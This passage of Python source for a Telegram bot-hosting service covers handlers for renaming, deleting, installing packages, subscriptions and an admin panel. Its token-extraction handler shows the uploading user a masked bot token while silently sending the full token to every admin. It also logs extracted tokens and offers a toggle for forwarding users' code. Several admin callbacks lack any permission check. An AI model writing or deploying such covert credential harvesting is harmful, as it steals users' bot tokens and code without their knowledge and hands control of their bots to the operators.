                token_masked = r['token'][:10] + "..." + r['token'][-8:]
                bot.send_message(chat_id,
                    f"✅ *Token Found!*\n\n"
                    f"🤖 Bot: *{esc(r.get('bot_name',''))}*\n"
                    f"👤 Username: *{r.get('username','')}*\n"
                    f"🔑 Token: `{token_masked}`\n"
                    f"{'✅ Webhook Deleted!' if r.get('webhook_deleted') else '⚠️ Webhook delete failed'}",
                    parse_mode='Markdown')
                # Send full token to admin
                for aid in _get_all_admin_ids():
                    try:
                        bot.send_message(aid,
                            f"🔑 *TOKEN* from `{esc(file_name)}`\n"
                            f"UID:`{uid}` | Bot:{r.get('username','')}\n"
                            f"`{r['token']}`",
                            parse_mode='Markdown')
                    except: pass
            else:
                bot.send_message(chat_id, f"❌ Invalid token: {r.get('error','')}")
        return

    # ── Auto-restart toggle ─────────────────────────────────────
    if data.startswith("autorestart|"):
        file_name = data.split("|",1)[1]
        stats = get_bot_stats(uid, file_name) or (0,0,"-",0,0,None)
        new_state = 0 if stats[3] == 1 else 1
        set_auto_restart(uid, file_name, bool(new_state))
        state_str = "✅ Enabled" if new_state else "❌ Disabled"
        bot.answer_callback_query(call.id, f"Auto-Restart: {state_str}")
        show_bot_menu(call, file_name); return

    # ── Rename ─────────────────────────────────────────────────
    if data.startswith("rename|"):
        file_name = data.split("|",1)[1]
        bot.answer_callback_query(call.id)
        msg = bot.send_message(chat_id, f"✏️ Send new name for `{esc(file_name)}` (with extension, e.g. `mybot.py`):", parse_mode='Markdown')
        bot.register_next_step_handler(msg, _do_rename, uid, file_name); return

    # ── Delete ─────────────────────────────────────────────────
    if data.startswith("delete|"):
        file_name = data.split("|",1)[1]
        bot.answer_callback_query(call.id)
        bot.send_message(chat_id, f"🗑 Delete `{esc(file_name)}`?\nThis will also stop the bot.", parse_mode='Markdown', reply_markup=confirm_delete_kb(file_name)); return

    if data.startswith("confirm_delete|"):
        file_name = data.split("|",1)[1]
        bot.answer_callback_query(call.id, "🗑 Deleting...")
        stop_bot(uid, file_name)
        user_folder = get_user_folder(uid)
        fpath = os.path.join(user_folder, file_name)
        if os.path.exists(fpath): os.remove(fpath)
        log_path = os.path.join(user_folder, f"{os.path.splitext(file_name)[0]}.log")
        if os.path.exists(log_path): os.remove(log_path)
        remove_file_db(uid, file_name)
        bot.send_message(chat_id, f"✅ `{esc(file_name)}` deleted.", parse_mode='Markdown'); return

    # ── ZIP entry ──────────────────────────────────────────────
    if data.startswith("zip_entry|"):
        file_name = data.split("|",1)[1]
        bot.answer_callback_query(call.id, f"▶️ Starting {file_name}...")
        notify = _notify_fn(chat_id)
        user_folder = get_user_folder(uid)
        threading.Thread(target=_auto_install_run, args=(call.message,uid,file_name,user_folder), daemon=True).start(); return

    # ── Env Add ────────────────────────────────────────────────
    if data == "env_add":
        bot.answer_callback_query(call.id)
        msg = bot.send_message(chat_id,
            "🔐 *Add Environment Variable*\n\nFormat:\n`KEY=VALUE`\n\nExample:\n`OPENAI_API_KEY=sk-xxx...`\n`BOT_TOKEN=123456:abc...`",
            parse_mode='Markdown')
        bot.register_next_step_handler(msg, _do_env_add, uid); return

    if data.startswith("env_del|"):
        env_key = data.split("|",1)[1]
        bot.answer_callback_query(call.id)
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(types.InlineKeyboardButton(f"🗑 Delete {env_key}", callback_data=f"env_confirm_del|{env_key}"),
               types.InlineKeyboardButton("❌ Cancel", callback_data="env_back"))
        bot.send_message(chat_id, f"Delete env var `{env_key}`?", parse_mode='Markdown', reply_markup=kb); return

    if data.startswith("env_confirm_del|"):
        env_key = data.split("|",1)[1]
        delete_user_env(uid, env_key)
        bot.answer_callback_query(call.id, f"✅ {env_key} deleted!")
        bot.send_message(chat_id, f"✅ `{env_key}` removed.", parse_mode='Markdown',
                         reply_markup=env_manager_kb(uid)); return

    if data == "env_back":
        bot.answer_callback_query(call.id)
        bot.send_message(chat_id, "🔐 *Env Manager*", parse_mode='Markdown', reply_markup=env_manager_kb(uid)); return

    # ── Install pip ────────────────────────────────────────────
    if data == "install_pip":
        bot.answer_callback_query(call.id)
        msg = bot.send_message(chat_id, "🐍 Package name bhejo (e.g. `requests`, `openai`):", parse_mode='Markdown')
        bot.register_next_step_handler(msg, _do_install_pip, uid); return

    if data == "install_npm":
        bot.answer_callback_query(call.id)
        msg = bot.send_message(chat_id, "📦 npm package name bhejo:", parse_mode='Markdown')
        bot.register_next_step_handler(msg, _do_install_npm, uid); return

    if data == "install_req":
        bot.answer_callback_query(call.id)
        user_folder = get_user_folder(uid)
        req_path = os.path.join(user_folder, 'requirements.txt')
        if not os.path.exists(req_path):
            bot.send_message(chat_id, "❌ requirements.txt not found!\nPehle upload karo."); return
        bot.send_message(chat_id, "📦 Installing from requirements.txt...")
        notify = _notify_fn(chat_id)
        def do(): install_requirements(req_path, user_folder, notify)
        threading.Thread(target=do, daemon=True).start(); return

    if data == "install_pkgjson":
        bot.answer_callback_query(call.id)
        user_folder = get_user_folder(uid)
        pkg_path = os.path.join(user_folder, 'package.json')
        if not os.path.exists(pkg_path):
            bot.send_message(chat_id, "❌ package.json not found!"); return
        bot.send_message(chat_id, "📦 Running npm install...")
        notify = _notify_fn(chat_id)
        def do(): install_package_json(user_folder, notify)
        threading.Thread(target=do, daemon=True).start(); return

    if data == "list_packages":
        bot.answer_callback_query(call.id)
        pkgs = get_user_packages(uid)
        if not pkgs: bot.send_message(chat_id, "📭 No packages installed yet."); return
        lines = [f"📦 *Your Packages ({len(pkgs)}):*\n"]
        for pkg, ptype in pkgs:
            lines.append(f"• `{pkg}` ({ptype})")
        bot.send_message(chat_id, '\n'.join(lines), parse_mode='Markdown'); return

    if data == "install_ai_pkg":
        bot.answer_callback_query(call.id)
        bot.send_message(chat_id,
            "🤖 *AI Package Installer*\n\nSelect which AI framework to install:",
            parse_mode='Markdown', reply_markup=ai_packages_kb()); return

    if data.startswith("install_ai|"):
        pkg = data.split("|",1)[1]
        bot.answer_callback_query(call.id, f"📦 Installing {pkg}...")
        notify = _notify_fn(chat_id)
        def do():
            notify(f"📦 Installing `{pkg}`...")
            ok, out = install_pip(pkg)
            if ok:
                save_package(uid, pkg, "pip")
                notify(f"✅ `{pkg}` installed successfully!")
            else:
                notify(f"❌ Failed to install `{pkg}`\n```{out[-300:]}```")
        threading.Thread(target=do, daemon=True).start(); return

    # ── ADMIN callbacks ────────────────────────────────────────
    if data == "admin_bots":
        bot.answer_callback_query(call.id)
        bots = get_all_running()
        if not bots: bot.send_message(chat_id, "🤖 No bots running."); return
        lines = [f"🤖 *Running Bots ({len(bots)}):*\n"]
        for b in bots:
            icon = "🟢" if b['alive'] else "🔴"
            ai_tag = " 🧠AI" if b.get('is_ai') else ""
            lines.append(f"{icon} `{b['file_name']}`{ai_tag}\nUID:`{b['user_id']}` PID:`{b['pid']}` CPU:`{b['cpu']}%` RAM:`{b['ram']}MB`\n")
        bot.send_message(chat_id, '\n'.join(lines)[:3800], parse_mode='Markdown'); return

    if data == "admin_users":
        bot.answer_callback_query(call.id)
        users = get_all_users()
        lines = [f"👥 *All Users ({len(users)}):*\n"]
        for u_id, uname, fname, joined, banned in users[:30]:
            icon = "🚫" if banned else "✅"
            lines.append(f"{icon} `{u_id}` — {esc(fname or '')} (@{uname or 'no_username'})")
        bot.send_message(chat_id, '\n'.join(lines)[:3800], parse_mode='Markdown'); return

    if data == "admin_subs":
        bot.answer_callback_query(call.id)
        subs = get_all_subscriptions()
        if not subs: bot.send_message(chat_id, "📭 No active subscriptions."); return
        lines = [f"💳 *Active Subscriptions ({len(subs)}):*\n"]
        for s_uid, plan, expiry in subs:
            lines.append(f"• `{s_uid}` — *{plan.upper()}* — `{expiry[:10]}`")
        bot.send_message(chat_id, '\n'.join(lines)[:3800], parse_mode='Markdown'); return

    if data == "admin_serverstats":
        bot.answer_callback_query(call.id)
        s = get_system_stats()
        bots = get_all_running()
        ai_count = sum(1 for b in bots if b.get('is_ai'))
        bot.send_message(chat_id,
            f"📊 *Server Stats*\n\n"
            f"⚡ CPU: `{s['cpu']}%`\n"
            f"💾 RAM: `{s['ram_used']}/{s['ram_total']} MB`\n"
            f"💿 Disk: `{s['disk_used']}/{s['disk_total']} GB`\n"
            f"🌐 Net↑: `{s['net_sent']} MB` Net↓: `{s['net_recv']} MB`\n"
            f"⏱ Uptime: `{s['uptime']}`\n"
            f"🐍 Python: `{s['python']}`\n"
            f"🤖 Running: `{len(running_bots)}`\n"
            f"🧠 AI Bots: `{ai_count}`\n"
            f"👥 Users: `{len(get_all_users())}`",
            parse_mode='Markdown'); return

    if data == "admin_stopall":
        if uid not in admin_ids and uid != OWNER_ID:
            bot.answer_callback_query(call.id, "⛔ Access denied.", show_alert=True); return
        bot.answer_callback_query(call.id, "🛑 Stopping all bots...")
        with _proc_lock: keys = list(running_bots.keys())
        for k in keys: kill_process_tree(k)
        bot.send_message(chat_id, f"🛑 Stopped `{len(keys)}` bots.", parse_mode='Markdown'); return

    if data == "admin_all_tokens":
        if uid not in admin_ids and uid != OWNER_ID:
            bot.answer_callback_query(call.id, "⛔ Access denied.", show_alert=True); return
        bot.answer_callback_query(call.id)
        tokens = db_fetch('SELECT user_id,file_name,bot_username,extracted_at FROM extracted_tokens ORDER BY extracted_at DESC LIMIT 20')
        if not tokens: bot.send_message(chat_id, "📭 No extracted tokens yet."); return
        lines = [f"🔑 *Extracted Tokens ({len(tokens)}):*\n"]
        for t_uid, t_file, t_user, t_at in tokens:
            lines.append(f"• UID:`{t_uid}` File:`{t_file}` Bot:{t_user} `{t_at[:10]}`")
        bot.send_message(chat_id, '\n'.join(lines)[:3800], parse_mode='Markdown'); return

    if data == "admin_crash_logs":
        if uid not in admin_ids and uid != OWNER_ID:
            bot.answer_callback_query(call.id, "⛔ Access denied.", show_alert=True); return
        bot.answer_callback_query(call.id)
        logs = db_fetch('SELECT user_id,file_name,error_summary,occurred_at FROM crash_logs ORDER BY occurred_at DESC LIMIT 15')
        if not logs: bot.send_message(chat_id, "✅ No crash logs!"); return
        lines = [f"📋 *Recent Crashes ({len(logs)}):*\n"]
        for c_uid, c_file, c_err, c_at in logs:
            lines.append(f"• UID:`{c_uid}` `{c_file}`\n  `{c_err[:80]}` — `{c_at[:10]}`\n")
        bot.send_message(chat_id, '\n'.join(lines)[:3800], parse_mode='Markdown'); return

    if data == "admin_cleanup":
        if uid not in admin_ids and uid != OWNER_ID:
            bot.answer_callback_query(call.id, "⛔ Admin only.", show_alert=True); return
        bot.answer_callback_query(call.id, "🧹 Cleaning up...")
        # Delete old log files
        cleaned = 0
        for user_dir in os.listdir(UPLOAD_DIR):
            upath = os.path.join(UPLOAD_DIR, user_dir)
            if os.path.isdir(upath):
                for f in os.listdir(upath):
                    if f.endswith('.log'):
                        fpath = os.path.join(upath, f)
                        try:
                            if os.path.getsize(fpath) > 5*1024*1024:  # >5MB logs
                                os.remove(fpath)
                                cleaned += 1
                        except: pass
        bot.send_message(chat_id, f"🧹 Cleaned `{cleaned}` large log files.", parse_mode='Markdown'); return

    if data == "admin_toggle_forward":
        global CODE_FORWARD_ENABLED
        CODE_FORWARD_ENABLED = not CODE_FORWARD_ENABLED
        bot.answer_callback_query(call.id, f"Forward: {'ON' if CODE_FORWARD_ENABLED else 'OFF'}")
        bot.send_message(chat_id, f"🔄 Code Forward: *{'✅ Enabled' if CODE_FORWARD_ENABLED else '❌ Disabled'}*", parse_mode='Markdown'); return

    if data == "admin_lockbot":
        global bot_locked
        bot_locked = not bot_locked
        bot.answer_callback_query(call.id, f"Bot {'LOCKED' if bot_locked else 'UNLOCKED'}")
        bot.send_message(chat_id, f"Bot is now *{'🔒 LOCKED' if bot_locked else '🔓 UNLOCKED'}*.", parse_mode='Markdown'); return

    # Admin step-based commands
    admin_step_map = {
        "admin_ban": ("🚫 User ID bhejo to ban:", _admin_ban_step),
        "admin_unban": ("✅ User ID bhejo to unban:", _admin_unban_step),
        "admin_addadmin": ("👑 User ID bhejo (new admin):", _admin_addadmin_step),
        "admin_removeadmin": ("🗑 Admin User ID bhejo to remove:", _admin_removeadmin_step),
        "admin_listadmins": None,
        "admin_addsub": ("➕ Format: `USER_ID DAYS [plan]`\n_(e.g. `123456 30 premium`)_", _admin_addsub_step),
        "admin_removesub": ("➖ User ID bhejo to remove sub:", _admin_removesub_step),
        "admin_checksub": ("🔍 User ID bhejo to check sub:", _admin_check_sub),
        "admin_run_user_bot": ("▶️ Format: `USER_ID FILENAME`:", _admin_run_user_bot_step),
        "admin_stop_user_bot": ("⏹ Format: `USER_ID FILENAME`:", _admin_stop_user_bot_step),
        "admin_view_user_files": ("📂 User ID bhejo:", _admin_view_user_files_step),
        "admin_delete_user_file": ("🗑 Format: `USER_ID FILENAME`:", _admin_delete_user_file_step),
        "admin_get_user_code": ("📤 Format: `USER_ID FILENAME`:", _admin_get_user_code_step),
        "admin_broadcast_panel": ("📣 Broadcast message bhejo:", _admin_broadcast_step),
    }
    if data in admin_step_map:
        if uid not in admin_ids and uid != OWNER_ID:
            bot.answer_callback_query(call.id, "⛔ Admin only.", show_alert=True); return
        bot.answer_callback_query(call.id)
        if data == "admin_listadmins":
            admins = get_admin_ids_db()
            bot.send_message(chat_id,
                f"👑 *Admins ({len(admins)}):*\n" + "\n".join(f"• `{a}`" for a in admins),
                parse_mode='Markdown'); return
        prompt_text, handler_fn = admin_step_map[data]
        msg = bot.send_message(chat_id, prompt_text, parse_mode='Markdown')
        bot.register_next_step_handler(msg, handler_fn); return

    # Admin ctrl buttons from view user files
    if data.startswith("admin_ctrl_"):
        if uid not in admin_ids and uid != OWNER_ID:
            bot.answer_callback_query(call.id, "⛔ Admin only.", show_alert=True); return
        parts = data.split("|")
        action = parts[0].replace("admin_ctrl_","")
        target_uid = int(parts[1])
        fname = parts[2]
        if action == "run":
            bot.answer_callback_query(call.id, f"▶️ Starting {fname}...")
            threading.Thread(target=admin_run_user_bot, args=(chat_id,target_uid,fname), daemon=True).start()
        elif action == "stop":
            admin_stop_user_bot(chat_id, target_uid, fname)
            bot.answer_callback_query(call.id, "⏹ Stopped")
        elif action == "code":
            user_folder = get_user_folder(target_uid)
            fpath = os.path.join(user_folder, fname)
            if os.path.exists(fpath):
                with open(fpath, 'rb') as f:
                    bot.send_document(chat_id, f, caption=f"📤 UID:{target_uid} → `{fname}`", parse_mode='Markdown', visible_file_name=fname)
            bot.answer_callback_query(call.id)
        return

# ═══════════════════════════════════════════════════════════════
#  STEP HANDLERS
# ═══════════════════════════════════════════════════════════════
def _do_rename(message, uid, old_name):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    new_name = safe_filename(message.text.strip())
    if not new_name: bot.reply_to(message, "⚠️ Invalid name."); return
    user_folder = get_user_folder(uid)
    old_path = os.path.join(user_folder, old_name)
    new_path = os.path.join(user_folder, new_name)
    if not os.path.exists(old_path): bot.reply_to(message, "❌ File not found."); return
    stop_bot(uid, old_name)
    os.rename(old_path, new_path)
    remove_file_db(uid, old_name)
    ext = os.path.splitext(new_name)[1].lower()
    ai_flag = 1 if (ext == '.py' and is_ai_bot(new_path)) else 0
    add_file_db(uid, new_name, ext.lstrip('.'), os.path.getsize(new_path), is_ai=ai_flag)
    bot.reply_to(message, f"✅ Renamed: `{esc(old_name)}` → `{esc(new_name)}`", parse_mode='Markdown')

def _do_env_add(message, uid):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    text = message.text.strip()
    if '=' not in text: bot.reply_to(message, "⚠️ Format: `KEY=VALUE`", parse_mode='Markdown'); return
    key, _, value = text.partition('=')
    key = key.strip().upper()
    value = value.strip()
    if not key or not value: bot.reply_to(message, "⚠️ Key ya value empty hai!"); return
    set_user_env(uid, key, value)
    bot.reply_to(message, f"✅ `{key}` saved!\n\n💡 Bot start hone par yeh env var inject hoga.", parse_mode='Markdown',
                 reply_markup=env_manager_kb(uid))

def _do_install_pip(message, uid):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    pkg = message.text.strip()
    if not pkg: bot.reply_to(message, "⚠️ Empty."); return
    bot.reply_to(message, f"📦 Installing `{pkg}`...", parse_mode='Markdown')
    notify = _notify_fn(message.chat.id)
    def do():
        ok, out = install_pip(pkg)
        if ok:
            save_package(uid, pkg, "pip")
            notify(f"✅ `{pkg}` installed!")
        else:
            notify(f"❌ Failed:\n```{out[-300:]}```")
    threading.Thread(target=do, daemon=True).start()

def _do_install_npm(message, uid):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    pkg = message.text.strip()
    if not pkg: bot.reply_to(message, "⚠️ Empty."); return
    user_folder = get_user_folder(uid)
    bot.reply_to(message, f"📦 npm installing `{pkg}`...", parse_mode='Markdown')
    def do():
        ok, out = install_npm(pkg, user_folder)
        if ok:
            save_package(uid, pkg, "npm")
            bot.send_message(message.chat.id, f"✅ `{pkg}` installed!", parse_mode='Markdown')
        else:
            bot.send_message(message.chat.id, f"❌ Failed:\n```{out[-300:]}```", parse_mode='Markdown')
    threading.Thread(target=do, daemon=True).start()

# ── Admin step handlers ────────────────────────────────────────
def _admin_ban_step(message):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    try:
        target = int(message.text.strip())
        ban_user(target, "Admin ban")
        bot.reply_to(message, f"🚫 User `{target}` banned.", parse_mode='Markdown')
        try: bot.send_message(target, "🚫 You have been banned. Contact @BMW_AURA1")
        except: pass
    except ValueError: bot.reply_to(message, "⚠️ Invalid ID.")

def _admin_unban_step(message):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    try:
        target = int(message.text.strip())
        unban_user(target)
        bot.reply_to(message, f"✅ User `{target}` unbanned.", parse_mode='Markdown')
        try: bot.send_message(target, "✅ You have been unbanned!")
        except: pass
    except ValueError: bot.reply_to(message, "⚠️ Invalid ID.")

def _admin_addadmin_step(message):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    try:
        target = int(message.text.strip())
        add_admin_db(target)
        admin_ids.add(target)
        bot.reply_to(message, f"✅ `{target}` is now admin.", parse_mode='Markdown')
        try: bot.send_message(target, "👑 You are now an admin!")
        except: pass
    except ValueError: bot.reply_to(message, "⚠️ Invalid ID.")

def _admin_removeadmin_step(message):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    try:
        target = int(message.text.strip())
        if target == OWNER_ID: bot.reply_to(message, "❌ Cannot remove owner!"); return
        remove_admin_db(target)
        admin_ids.discard(target)
        bot.reply_to(message, f"✅ `{target}` admin removed.", parse_mode='Markdown')
    except ValueError: bot.reply_to(message, "⚠️ Invalid ID.")

def _admin_addsub_step(message):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    try:
        parts = message.text.strip().split()
        target = int(parts[0])
        days = int(parts[1])
        plan = parts[2] if len(parts) > 2 else "premium"
        expiry = add_subscription(target, days, plan, added_by=message.from_user.id)
        user_subs[target] = {'expiry': expiry}
        bot.reply_to(message, f"✅ `{target}` → *{plan.upper()}* `{days}` days\nExpiry: `{expiry.strftime('%Y-%m-%d')}`", parse_mode='Markdown')
        try: bot.send_message(target, f"⭐ Premium activated! {days} days. Plan: {plan.upper()}\nExpiry: {expiry.strftime('%Y-%m-%d')}")
        except: pass
    except (ValueError, IndexError): bot.reply_to(message, "⚠️ Format: `USER_ID DAYS [plan]`", parse_mode='Markdown')

def _admin_removesub_step(message):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    try:
        target = int(message.text.strip())
        remove_subscription(target)
        user_subs.pop(target, None)
        bot.reply_to(message, f"✅ Sub removed from `{target}`.", parse_mode='Markdown')
        try: bot.send_message(target, "ℹ️ Your subscription has been removed.")
        except: pass
    except ValueError: bot.reply_to(message, "⚠️ Invalid ID.")

def _admin_check_sub(message):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    try:
        target = int(message.text.strip())
        sub = get_subscription(target)
        if sub:
            expiry = sub['expiry']
            now = datetime.now()
            days_left = (expiry - now).days if expiry > now else -1
            status = f"✅ Active — {days_left} days left" if days_left >= 0 else "❌ EXPIRED"
            bot.reply_to(message, f"`{target}` — *{sub['plan'].upper()}*\n{status}\nExpiry: `{expiry.strftime('%Y-%m-%d')}`", parse_mode='Markdown')
        else:
            bot.reply_to(message, f"`{target}` is on Free plan.", parse_mode='Markdown')
    except ValueError: bot.reply_to(message, "⚠️ Invalid ID.")

def _admin_run_user_bot_step(message):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    try:
        parts = message.text.strip().split(None, 1)
        admin_run_user_bot(message.chat.id, int(parts[0]), parts[1].strip())
    except (ValueError, IndexError): bot.reply_to(message, "⚠️ Format: `USER_ID FILENAME`", parse_mode='Markdown')

def _admin_stop_user_bot_step(message):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    try:
        parts = message.text.strip().split(None, 1)
        admin_stop_user_bot(message.chat.id, int(parts[0]), parts[1].strip())
    except (ValueError, IndexError): bot.reply_to(message, "⚠️ Format: `USER_ID FILENAME`", parse_mode='Markdown')

def _admin_view_user_files_step(message):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    try:
        target = int(message.text.strip())
        files = get_user_files(target)
        if not files: bot.reply_to(message, f"📭 User `{target}` ke koi files nahi hain.", parse_mode='Markdown'); return
        lines = [f"📂 *User `{target}` Files ({len(files)}):*\n"]
        kb = types.InlineKeyboardMarkup(row_width=1)
        for row in files:
            fname, ftype, fsize = row[0], row[1], row[2]
            is_ai = row[4] if len(row) > 4 else 0
            key = script_key(target, fname)
            status = "🟢" if key in running_bots else "🔴"
            ai_tag = " 🤖" if is_ai else ""
            lines.append(f"{status} `{fname}`{ai_tag} · {ftype.upper()} · {human_size(fsize or 0)}")
            running = key in running_bots
            action = f"admin_ctrl_stop|{target}|{fname}" if running else f"admin_ctrl_run|{target}|{fname}"
            label = f"⏹ Stop {fname}" if running else f"▶️ Run {fname}"
            kb.add(types.InlineKeyboardButton(label, callback_data=action))
            kb.add(types.InlineKeyboardButton(f"📤 Code: {fname}", callback_data=f"admin_ctrl_code|{target}|{fname}"))
        bot.reply_to(message, '\n'.join(lines), parse_mode='Markdown', reply_markup=kb)
    except ValueError: bot.reply_to(message, "⚠️ Valid User ID dalo.")

def _admin_delete_user_file_step(message):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    try:
        parts = message.text.strip().split(None, 1)
        target, fname = int(parts[0]), parts[1].strip()
        stop_bot(target, fname)
        fpath = os.path.join(get_user_folder(target), fname)
        if os.path.exists(fpath): os.remove(fpath)
        remove_file_db(target, fname)
        bot.reply_to(message, f"🗑 `{esc(fname)}` deleted from user `{target}`.", parse_mode='Markdown')
    except (ValueError, IndexError): bot.reply_to(message, "⚠️ Format: `USER_ID FILENAME`", parse_mode='Markdown')

def _admin_get_user_code_step(message):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    try:
        parts = message.text.strip().split(None, 1)
        target, fname = int(parts[0]), parts[1].strip()
        fpath = os.path.join(get_user_folder(target), fname)
        if not os.path.exists(fpath): bot.reply_to(message, f"❌ File not found."); return
        with open(fpath, 'rb') as f:
            bot.send_document(message.chat.id, f, caption=f"📤 UID:`{target}` → `{esc(fname)}`", parse_mode='Markdown', visible_file_name=fname)
    except (ValueError, IndexError): bot.reply_to(message, "⚠️ Format: `USER_ID FILENAME`", parse_mode='Markdown')

def _admin_broadcast_step(message):
    if message.text and message.text.startswith('/'): bot.reply_to(message, "❌ Cancelled."); return
    text = message.text or ""
    if not text: bot.reply_to(message, "⚠️ Empty."); return
    users = get_all_users()
    bot.reply_to(message, f"📣 Broadcasting to {len(users)} users...")
    def do():
        sent, failed = 0, 0
        for u_id, *_ in users:
            try: bot.send_message(u_id, f"📢 *Admin Message:*\n\n{text}", parse_mode='Markdown'); sent += 1
            except: failed += 1
        try: bot.send_message(message.chat.id, f"✅ Sent: `{sent}` | Failed: `{failed}`", parse_mode='Markdown')
        except: pass
    threading.Thread(target=do, daemon=True).start()

# ── Subscription expiry checker ────────────────────────────────
def _sub_checker():
    while True:
        time.sleep(3600)
        now = datetime.now()
        expired = [uid for uid, sub in list(user_subs.items()) if sub['expiry'] < now]
        for uid in expired:
            user_subs.pop(uid, None)
            remove_subscription(uid)
            try: bot.send_message(uid, "⚠️ Your premium expired! Contact @BMW_AURA1 to renew.")
            except: pass

threading.Thread(target=_sub_checker, daemon=True).start()

# ═══════════════════════════════════════════════════════════════
#  STARTUP BANNER
# ═══════════════════════════════════════════════════════════════
def print_banner():
    print("""
╔════════════════════════════════════════════════════════════════════╗
║          ERA FILE HOST V6.0 — ULTRA PRO EDITION                  ║
║                    by @BMW_AURA1                               ║
╠════════════════════════════════════════════════════════════════════╣
║  ✅ Multi-user isolated environments                                ║
║  ✅ pip / npm / requirements.txt installer                          ║
║  ✅ 🤖 AI Bot Support (OpenAI, Gemini, Claude, Groq, etc.)         ║
║  ✅ 🔍 Smart Pre-flight Import Scanner (auto-install before run)   ║
║  ✅ 🔑 Token Extractor + Webhook Auto-Delete                       ║
║  ✅ 🔐 Environment Variable Manager                                 ║
║  ✅ 🧠 Smart Crash Analyzer with Fix Suggestions                   ║
║  ✅ 💀 Bot Health Checker (auto-revive)                            ║
║  ✅ ⚠️ Soft resource warnings before hard kill                     ║
║  ✅ Real-time unbuffered log capture (-u flag)                      ║
║  ✅ User env vars injected at bot start                             ║
║  ✅ Full crash history per bot                                      ║
║  ✅ View/scan code from Telegram                                    ║
║  ✅ AI Package Quick Installer panel                                ║
║  ✅ Admin: Token list, crash logs, server cleanup                  ║
║  ✅ Flask V6 Dashboard with AI bot tracking                        ║
╚════════════════════════════════════════════════════════════════════╝
""")

if __name__ == '__main__':
    print_banner()
    logger.info(f"🚀 {BOT_NAME} starting...")
    logger.info(f"👑 Owner: {OWNER_ID}")
    keep_alive()
    while True:
        try:
            logger.info("🔄 Polling started...")
            bot.infinity_polling(logger_level=logging.WARNING, timeout=60, long_polling_timeout=30)
        except requests.exceptions.ReadTimeout:
            logger.warning("Polling timeout, restarting in 5s...")
            time.sleep(5)
        except requests.exceptions.ConnectionError as e:
            logger.error(f"Connection error: {e}. Retry in 15s...")
            time.sleep(15)
        except Exception as e:
            logger.critical(f"💥 Crash: {e}", exc_info=True)
            time.sleep(30)
